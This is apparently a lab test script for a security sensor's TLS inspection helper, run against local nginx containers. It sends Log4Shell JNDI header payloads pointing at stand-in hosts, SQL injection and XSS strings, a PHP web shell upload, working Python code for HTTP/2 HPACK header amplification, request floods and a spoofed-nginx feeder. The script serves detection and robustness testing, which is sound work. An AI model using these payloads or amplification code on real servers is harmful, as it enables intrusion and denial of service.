#!/bin/bash
# Lab for the review fixes of 19.12.2026 (inside WSL, x86_64). The helper runs natively as root in the WSL distribution (the
# nginx containers' processes are visible there), so at most two containers run at a time: the web server and one client.
#   tls-fix.sh fake <binary>            a local user's fake "nginx" tries to feed and flood the helper (review H2)
#   tls-fix.sh func <binary>            functional run: attacks -> findings with place and masked excerpt (H3/H4)
#   tls-fix.sh h2amp <binary>           HTTP/2 header amplification against the helper, helper RSS (H1)
#   tls-fix.sh perf <binary> <conns> <qps> <GET|POST1k|POST16k>   nginx latency / CPU and helper CPU / RSS / loss
#   tls-fix.sh h2cpu <binary>           730 kbit/s of tiny HEADERS frames against the helper: CPU, cost gaps, no stop (second review F1)
#   tls-fix.sh flood <binary>           8800 requests/s plus 12 requests with a Log4Shell header: how many are found (F4)
#   tls-fix.sh fake0 <binary>           a fake nginx as root in another container (F8)
# Needs: images spike-nginx-u24 and spike-client, python3, setpriv. The binary is a release build with --features tls-bpf.
CMD=$1; BIN=${2:-/tmp/tyrosecd-new}; shift 2
IMG=${IMG:-spike-nginx-u24}
OUT=/tmp/tlsfix-helper.$$.out
net() { docker network inspect tlsfix-net >/dev/null 2>&1 || docker network create tlsfix-net >/dev/null; }
web() { net; docker rm -f tlsfix-nginx >/dev/null 2>&1; docker run -d --name tlsfix-nginx --network tlsfix-net --network-alias tlsfixweb $IMG >/dev/null; sleep 2; }
helper() { export TYROSD_TLS_RATE=${RATE:-0}; "$BIN" tls helper --secs "$1" --batch-ms 20 ${2:-}  >"$OUT" 2>&1 & HP=$!; sleep 4; }
finish() { wait $HP 2>/dev/null; docker rm -f tlsfix-nginx tlsfix-evil >/dev/null 2>&1; }
last_stats() { grep '"t":"stats"' "$OUT" | tail -1; }
show() { [ -n "$SHOWRAW" ] && grep stats "$OUT" | tail -1 | cut -c1-1500; python3 - "$OUT" "$@" <<'PY'
import json, sys
f = [json.loads(l) for l in open(sys.argv[1]) if l.startswith('{')]
st = [x for x in f if x.get('t') == 'stats']
fi = [x for x in f if x.get('t') == 'finding']
hello = [x for x in f if x.get('t') == 'hello']
if hello:
    h = hello[0]
    print('hello: ident', h.get('ident'), 'attached programs', h['attached']['programs'], 'failed', h['attached']['failed'][:2], 'sha', h.get('bpf_sha256', '-')[:12], 'unsupported', [(u['comm'], u['reason'], u['pids'][:3]) for u in h['unsupported']])
print('findings:', len(fi))
for x in fi[:12]:
    print('  ', x['ip'], x['rule'], 'target=', x['target'], 'pos=', x.get('pos'), 'len=', x.get('len'), 'snippet=', repr(x['snippet']))
if st:
    s = st[-1]
    u = s['user']; k = s['kernel']
    print('events', u['tls_events'], 'reqs', u['tls_reqs_parsed'], 'early', u.get('tls_heads_early'), 'lenient', u.get('tls_reqs_lenient'), 'gap_conns', u['tls_gap_conns'], 'unreadable', u['tls_conns_unreadable'], 'h2', u['tls_reqs_h2'])
    print('kernel', {a: b for a, b in k.items()})
    print('skipped: reqs', u.get('tls_reqs_skipped_budget'), 'bodies', u.get('tls_bodies_skipped_budget'), 'unparsable', u.get('tls_reqs_unparsable'), 'truncated bodies', u.get('tls_bodies_truncated'))
    print('judge', s.get('judge'), 'throttle', s.get('throttle'))
    print('helper cpu_ms', s['cpu_ms'], 'rss_kb', s['rss_kb'], 'rss_anon_kb', s.get('rss_anon_kb'), 'held', s['held'])
stops = [x for x in f if x.get('t') in ('stop', 'throttle', 'shed')]
print('events:', stops)
PY
}

case $CMD in
fake|fake0)
  [ "$CMD" = fake0 ] && EVIL_USER=0:0
  web
  cat >/tmp/tlsfix-evil.sh <<'EVIL'
cd /tmp && cp /usr/bin/openssl ./nginx
openssl req -x509 -newkey rsa:2048 -nodes -days 1 -subj /CN=e -keyout k -out c 2>/dev/null
# the "server" half sends what the "client" half then READS - for the sensor that is a request with a peer of the attacker's choosing
REQ='GET /?q=1 HTTP/1.1
Host: h
X-Forwarded-For: 203.0.113.99
X-Evil: ${jndi:ldap://e.example/a}

'
( sleep 2; printf "$REQ"; sleep 1; for i in $(seq 1 6000); do printf 'GET /%s HTTP/1.1
Host: h
X-Forwarded-For: 203.0.113.%s

' $i $((i % 250)); done; sleep 2 ) | ./nginx s_server -accept 4443 -cert c -key k -quiet >/dev/null 2>&1 &
sleep 1
( sleep 12 ) | ./nginx s_client -connect 127.0.0.1:4443 -quiet >/dev/null 2>&1
echo evil-done
EVIL
  helper 40
  docker run --rm --name tlsfix-evil --user ${EVIL_USER:-1000:1000} --entrypoint sh -v /tmp/tlsfix-evil.sh:/evil.sh:ro $IMG /evil.sh 2>&1 | tail -2
  sleep 3
  kill -TERM $HP 2>/dev/null
  finish
  show
  ;;
func)
  web
  helper 40 --include-uri
  CL="docker run --rm --name tlsfix-client --network tlsfix-net spike-client"
  $CL bash -c '
    U=https://tlsfixweb
    curl -sk --http1.1 $U/plain -o /dev/null
    sleep 1.1
    curl -sk --http1.1 -X POST -d "name=Erika Mustermann&street=Hauptstr 5&phone=0301234567&pin=4711&password=correct horse battery staple&id=1 union select 1,2,3-- -" $U/post -o /dev/null
    sleep 1.1
    curl -sk --http1.1 -X POST -H "Content-Type: application/json" -d "{\"a\":{\"b\":\"<script>alert(1)</script>\"},\"pw\":\"secret-value-123\"}" $U/post -o /dev/null
    sleep 1.1
    curl -sk --http1.1 -H "X-Api-Version: \${jndi:ldap://evil.example/a}" $U/h -o /dev/null
    sleep 1.1
    curl -sk --http1.1 -H "Origin: \${jndi:ldap://origin.example/a}" -H "Upgrade: foo" -H "Connection: Upgrade" $U/o $U/after-upgrade -o /dev/null -o /dev/null
    sleep 1.1
    curl -sk --http1.1 -X POST -H "Transfer-Encoding: chunked" -d "q=1 union select 1,2" $U/post -o /dev/null
    sleep 1.1
    head -c 100000 /dev/zero | tr "\0" A > /tmp/big; (head -c 40000 /dev/zero | tr "\0" A; echo -n "&q=1 union select 1,2,3&"; head -c 20000 /dev/zero | tr "\0" B) > /tmp/mid
    curl -sk --http1.1 -X POST --data-binary @/tmp/mid $U/mid -o /dev/null
    sleep 1.1
    curl -sk --http1.1 --form-string "c=<?php system(\$_GET[x]); ?>" -F "f=@/tmp/big;filename=shell.php" $U/up -o /dev/null
    sleep 1.1
    curl -sk --http2 -X POST -d "q=1 union select 1,2,3-- -" $U/h2post -o /dev/null
    sleep 1.1
    curl -sk --http2 -H "X-Test: \${jndi:ldap://h2.example/x}" $U/h2h -o /dev/null
    sleep 1.1
    printf "GET /raw HTTP/1.1\r\nHost: web\r\nX-Ctl: a\001b\r\nX-Evil: \${jndi:ldap://ctl.example/a}\r\n\r\n" | openssl s_client -quiet -connect tlsfixweb:443 2>/dev/null >/dev/null
    sleep 1.1
    echo clients-done
  '
  sleep 3
  kill -TERM $HP 2>/dev/null
  finish
  show
  ;;
h2amp)
  web
  IP=$(docker inspect tlsfix-nginx --format '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}')
  helper 40
  python3 - "$IP" <<'PY'
import socket, ssl, sys, time
ip = sys.argv[1]
big = b'v' * 3800
def lit_idx(name, val):  # literal with incremental indexing, new name
    out = bytes([0x40, len(name)]) + name
    n = len(val)
    out += bytes([0x7f]); r = n - 127
    while r >= 128:
        out += bytes([(r % 128) | 0x80]); r //= 128
    out += bytes([r]) + val
    return out
def frame(ty, fl, sid, p):
    return len(p).to_bytes(3, 'big') + bytes([ty, fl]) + sid.to_bytes(4, 'big') + p
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
ctx.set_alpn_protocols(['h2'])
socks = []
for c in range(40):
    s = socket.create_connection((ip, 443)); t = ctx.wrap_socket(s, server_hostname='web')
    if t.selected_alpn_protocol() != 'h2':
        print('no h2'); sys.exit(1)
    raw = b'PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n' + frame(4, 0, 0, b'')
    raw += frame(1, 0x5, 1, bytes([0x82, 0x84, 0x86]) + lit_idx(b'x-big', big))
    for i in range(127):
        raw += frame(1, 0x4, 3 + 2 * i, bytes([0x83, 0x84, 0x86]) + bytes([0xbe]) * 2)
    t.sendall(raw); socks.append(t)
time.sleep(6)
print('sent 40 connections x 128 streams')
PY
  sleep 8
  kill -TERM $HP 2>/dev/null
  finish
  show
  ;;
perf)
  C=$1; Q=$2; M=${3:-GET}; DUR=${DUR:-20}
  web
  [ "$BIN" != none ] && helper $((DUR + 14))
  WP=$(docker top tlsfix-nginx -eo pid,args | awk '/worker/{print $1}')
  ticks() { s=0; for p in $WP; do set -- $(sed -E 's/^[0-9]+ \(.*\) //' /proc/$p/stat); s=$((s + ${12} + ${13})); done; echo $s; }
  t0=$(ticks)
  case $M in
    POST1k) ARGS="-m POST -d $(head -c 1024 /dev/zero | tr '\0' A) https://tlsfixweb/post";;
    POST16k) ARGS="-m POST -d $(head -c 16384 /dev/zero | tr '\0' A) https://tlsfixweb/post";;
    *) ARGS="https://tlsfixweb/";;
  esac
  RES=$(docker run --rm --name tlsfix-evil --network tlsfix-net spike-client hey -z ${DUR}s -c $C -q $Q $ARGS 2>&1)
  t1=$(ticks)
  echo "run bin=$(basename $BIN) c=$C q=$Q rate=$((C*Q)) $M nginx_cpu_ms=$(( (t1-t0)*10 )) (=$(( (t1-t0)*10*100/(DUR*1000) ))% of one core)"
  echo "$RES" | grep -E "Requests/sec|  50% in|  99% in|^  \[[0-9]{3}\]|Error" | sed 's/^ */   /' | head -6
  if [ "$BIN" != none ]; then
    wait $HP 2>/dev/null
    show | grep -E "^events|^kernel|^judge|^helper"
  fi
  docker rm -f tlsfix-nginx tlsfix-evil >/dev/null 2>&1
  ;;
h2cpu)
  # review F1 (second review): about 730 kbit/s of tiny HEADERS frames that name one 3.8 KB table entry again and again; before the cost
  # budget this cost the helper 8.8 s of CPU in 40 s and ended in `stop: cpu`. Now: a counted gap, no stop, CPU near the limit.
  web
  IP=$(docker inspect tlsfix-nginx --format '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}')
  helper 100
  python3 - "$IP" <<'PY'
import socket, ssl, sys, time
ip = sys.argv[1]
def lit_idx(name, val):
    out = bytes([0x40, len(name)]) + name
    n = len(val)
    out += bytes([0x7f]); r = n - 127
    while r >= 128:
        out += bytes([(r % 128) | 0x80]); r //= 128
    return out + bytes([r]) + val
def frame(ty, fl, sid, p):
    return len(p).to_bytes(3, 'big') + bytes([ty, fl]) + sid.to_bytes(4, 'big') + p
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
ctx.set_alpn_protocols(['h2'])
big = b'v' * 3800
socks = []; sent = 0; t0 = time.time()
for c in range(1020):
    try:
        s = socket.create_connection((ip, 443)); t = ctx.wrap_socket(s, server_hostname='web')
    except Exception as e:
        continue
    if t.selected_alpn_protocol() != 'h2':
        continue
    raw = b'PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n' + frame(4, 0, 0, b'')
    raw += frame(1, 0x5, 1, bytes([0x82, 0x84, 0x86]) + lit_idx(b'x-big', big))
    for i in range(120):
        raw += frame(1, 0x4, 3 + 2 * i, bytes([0x83, 0x84, 0x86]) + bytes([0xbe]) * 8)
    try:
        t.sendall(raw); sent += len(raw)
    except Exception:
        pass
    socks.append(t)
    # pace: about 730 kbit/s = 91 kB/s
    while sent / max(time.time() - t0, 0.001) > 91000:
        time.sleep(0.05)
print('sent %d connections, %d bytes in %.1f s = %.0f kbit/s' % (len(socks), sent, time.time() - t0, sent * 8 / 1000 / (time.time() - t0)))
time.sleep(5)
PY
  sleep 6
  kill -TERM $HP 2>/dev/null
  finish
  show
  python3 - "$OUT" <<'PY'
import json, sys
f = [json.loads(l) for l in open(sys.argv[1]) if l.startswith('{')]
st = [x for x in f if x.get('t') == 'stats']
if st:
    u = st[-1]['user']
    print('h2: cost_gaps', u.get('tls_h2_cost_gaps'), 'decoded_bytes', u.get('tls_h2_decoded_bytes'), 'conns_h2', u.get('tls_conns_h2'), 'cpu_ms', st[-1]['cpu_ms'])
print('stops:', [x for x in f if x.get('t') == 'stop'])
PY
  ;;
flood)
  # review F4: about 8800 requests per second (60 connections) while 12 requests with a Log4Shell header come in, one per second
  web
  helper 60
  docker run --rm -e FLOODC=${FLOODC:-60} --name tlsfix-evil --network tlsfix-net spike-client bash -c 'hey -z 28s -c ${FLOODC:-60} -q 150 https://tlsfixweb/ >/dev/null 2>&1 & sleep 3; for i in $(seq 1 12); do curl -sk --http1.1 -H "X-Api-Version: \${jndi:ldap://flood$i.example/a}" https://tlsfixweb/h$i -o /dev/null; sleep 1; done; wait; echo clients-done'
  sleep 2
  kill -TERM $HP 2>/dev/null
  finish
  show
  python3 - "$OUT" <<'PY'
import json, sys
f = [json.loads(l) for l in open(sys.argv[1]) if l.startswith('{')]
fi = [x for x in f if x.get('t') == 'finding' and 'flood' not in x.get('snippet', 'x') ]
print('attack findings (of 12):', len([x for x in f if x.get('t') == 'finding' and x.get('rule', '').startswith('tls.header')]))
st = [x for x in f if x.get('t') == 'stats']
if st:
    u = st[-1]['user']; k = st[-1]['kernel']
    print('skipped', u.get('tls_reqs_skipped_budget'), 'priority_judged', u.get('tls_reqs_priority_judged'), 'kernel rate_dropped', k.get('rate_dropped'), 'conn_dropped', k.get('conn_dropped'), 'head_reserve', k.get('head_reserve'))
print('blind windows:', len([x for x in f if x.get('t') == 'blind']), 'stops:', [x for x in f if x.get('t') == 'stop'])
PY
  ;;
esac
rm -f $OUT
